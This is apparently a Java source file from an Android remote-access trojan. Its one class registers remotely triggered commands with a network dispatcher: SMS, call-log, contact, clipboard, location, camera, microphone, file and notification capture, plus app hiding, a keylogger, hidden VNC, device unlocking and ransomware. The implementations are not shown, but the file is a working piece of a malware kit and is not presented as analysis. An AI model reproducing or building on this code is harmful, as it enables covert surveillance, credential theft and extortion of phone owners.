package com.fason.app.commands;

import com.fason.app.core.config.Capabilities;
import com.fason.app.core.network.Dispatcher;

import java.util.WeakHashMap;

public final class Commands {
    private static final WeakHashMap<Dispatcher, Boolean> REGISTERED = new WeakHashMap<>();

    private Commands() {}

    public static synchronized void registerAll(Dispatcher dispatcher) {
        if (REGISTERED.putIfAbsent(dispatcher, Boolean.TRUE) != null) return;
        dispatcher.register(new DeviceCommand());
        dispatcher.register(new PermissionsCommand());
        if (Capabilities.enabled(Capabilities.SMS)) dispatcher.register(new SmsCommand());
        if (Capabilities.enabled(Capabilities.CALLS)) dispatcher.register(new CallsCommand());
        if (Capabilities.enabled(Capabilities.CONTACTS)) dispatcher.register(new ContactsCommand());
        if (Capabilities.enabled(Capabilities.APPS)) dispatcher.register(new AppsCommand());
        if (Capabilities.enabled(Capabilities.VISIBILITY)) dispatcher.register(new VisibilityCommand());
        if (Capabilities.enabled(Capabilities.WIFI)) dispatcher.register(new WifiCommand());
        if (Capabilities.enabled(Capabilities.CLIPBOARD)) dispatcher.register(new ClipboardCommand());
        if (Capabilities.enabled(Capabilities.LOCATION)) dispatcher.register(new LocationCommand());
        if (Capabilities.enabled(Capabilities.CAMERA)) dispatcher.register(new CameraCommand());
        if (Capabilities.enabled(Capabilities.MIC)) dispatcher.register(new MicCommand());
        if (Capabilities.enabled(Capabilities.FILES)) dispatcher.register(new FilesCommand());
        if (Capabilities.enabled(Capabilities.NOTIFICATIONS)) dispatcher.register(new NotificationsCommand());
        if (Capabilities.enabled(Capabilities.KEYLOGGER)) dispatcher.register(new KeyloggerCommand());
        if (Capabilities.enabled(Capabilities.HVNC)) dispatcher.register(new HvncCommand());
        if (Capabilities.enabled(Capabilities.UNLOCK)) dispatcher.register(new UnlockCommand());
        if (Capabilities.enabled(Capabilities.RANSOME)) dispatcher.register(new RansomeCommand());
    }
}
